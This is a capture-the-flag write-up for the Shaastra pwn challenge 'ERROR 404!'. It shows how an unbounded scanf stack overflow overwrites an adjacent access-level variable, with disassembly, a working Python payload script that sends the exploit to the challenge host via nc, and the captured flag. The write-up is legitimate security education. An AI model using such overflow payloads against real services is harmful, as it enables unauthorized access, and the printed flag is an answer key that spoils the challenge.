# ERROR 404!

- **Category:** pwn
- **Points:** 200
- **Author:** K Teja

## Challenge

> We found an internal authentication gate, but every time we try to log in with our username, the server just throws an `ERROR 404!` and shuts us out. Only an administrator with the right access level can retrieve the secret file.
>
> `nc 34.14.161.157 5001`
>
> Flag format: `Shaastra{...}`

A single 64-bit ELF binary, `err`, is provided for local inspection.

## TL;DR

The program reads a username with `scanf("%s", buf)` into a 0x50-byte stack buffer with no length limit. An adjacent `int access_level` local, initialized to `0`, sits at `rbp-0x4`. Overflowing the buffer by 76 bytes and writing the 4-byte little-endian value `0x539` (1337) sets `access_level` to the value the flag check demands, which unlocks the read and print of `flag.txt`.

## Solution

### 1. Read the challenge

The prompt describes an authentication gate that rejects ordinary usernames with `Error 404 !` and only hands over a secret file to an administrator with the correct access level. This points at a hidden privilege check guarding a file read.

![step](img/00-desc.png)

```
nc 34.14.161.157 5001
```

### 2. Recon the binary

`file` and `readelf` show the protections. The binary is a non-PIE executable (`EXEC`), NX is enabled on the stack, and there is no stack canary. Input is taken through `scanf` and the flag is read from disk with `fgets`.

![step](img/01-recon.png)

```
file err
readelf -lsW err | grep -Ei 'GNU_STACK|canary|fgets|scanf'
```

Key observations:

- **PIE:** `Type: EXEC (Executable file)` — no PIE, fixed load address.
- **NX:** `GNU_STACK ... RW` — stack is not executable.
- **Canary:** none present.
- The import table references `fgets` (used to read `flag.txt`).

### 3. Enumerate functions and strings

The symbol table is tiny: besides the CRT glue there are only `main` and `vuln`. The strings confirm the logic: a `flag.txt` path, an `access_level` label, the `Error 404 !` rejection message, and the success string `y0u'v3 g0t 1t ! Fl@g: %s`.

![step](img/02-funcs.png)

```
nm err | sort
strings err
```

Relevant strings:

```
Enter your username: 
flag.txt
flag.txt missing on server
Error 404 !
access_level
```

### 4. Analyze the vulnerable function

Disassembling `vuln` reveals the whole bug:

```
40120f:  mov    rbp,rsp
401212:  sub    rsp,0xd0
401219:  mov    DWORD PTR [rbp-0x4],0x0        ; access_level = 0
...
401243:  lea    rax,[rbp-0x50]                 ; buf
401247:  lea    rdx,[rip+0xdcc]                ; "%s"
...
401259:  call   __isoc23_scanf@plt             ; scanf("%s", buf)  -- unbounded
40125e:  cmp    DWORD PTR [rbp-0x4],0x539       ; access_level == 1337 ?
401265:  jne    4012e0 <vuln+0xd6>             ; no -> "Error 404 !"
...                                             ; yes -> fopen/fgets flag.txt and print
```

The buffer `buf` is at `rbp-0x50` and the `int access_level` is at `rbp-0x4`, initialized to `0`. The `scanf("%s", buf)` has no field-width limit, so it writes past the end of `buf`. The gate at `vuln+0x54` compares `access_level` against `0x539` (decimal 1337); only an exact match reaches the `fopen`/`fgets` of `flag.txt` and prints the flag.

![step](img/03-vuln.png)

```
objdump -d -M intel err | sed -n '/<vuln>:/,/<_fini>:/p'
```

The overflow distance from the start of `buf` to `access_level` is `0x50 - 0x4 = 76` bytes. Writing 76 filler bytes followed by the 4-byte little-endian encoding of `0x539` lands the sentinel exactly on `access_level`. Because `scanf("%s")` stops only on whitespace (space, tab, newline), the embedded NUL bytes of `0x00000539` are copied verbatim and do not terminate the read.

### 5. Build and run the exploit

The payload is simply 76 filler bytes plus the little-endian `0x539`:

![step](img/04-exploit.png)

```
python3 solve.py remote
```

### 6. Retrieve the flag

Sending the payload to the live service passes the access-level check and prints the flag.

![step](img/05-flag.png)

```
python3 solve.py remote
```

Remote output:

```
Enter your username: y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

## Exploit / solve script

```python
#!/usr/bin/env python3
"""
ERROR 404! - Shaastra pwn (200 pts)

vuln():
    char buf[0x50];              # rbp-0x50
    int access_level = 0;        # rbp-0x4
    scanf("%s", buf);            # unbounded read -> stack overflow
    if (access_level == 0x539)   # 1337
        print flag.txt
    else
        puts("Error 404 !")

buf is 0x50 bytes below rbp, access_level sits at rbp-0x4.
Overflow distance = 0x50 - 0x4 = 76 bytes, then write 0x539 (little-endian).
scanf %s stops only on whitespace, so the embedded NUL bytes of 0x00000539
are copied verbatim into the integer.
"""
import sys, subprocess

payload = b"A" * 76 + (0x539).to_bytes(4, "little") + b"\n"

if len(sys.argv) > 1 and sys.argv[1] == "remote":
    subprocess.run(["nc", "-q3", "34.14.161.157", "5001"], input=payload)
else:
    subprocess.run(["./err"], input=payload)
```

## Flag

```
Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

## Takeaways

- `scanf("%s", buf)` has no bound and is as dangerous as `gets`; it reads until whitespace and will happily overflow a fixed-size stack buffer.
- Knowing the local variable layout matters: here the overflow target was not a saved return address but an adjacent `int` on the same stack frame, 76 bytes past the start of the buffer.
- When the check is an exact comparison (`cmp ..., 0x539`), the exploit only needs to write that precise integer sentinel in the correct byte order; the NUL bytes in `0x00000539` are no obstacle because `%s` terminates only on whitespace.
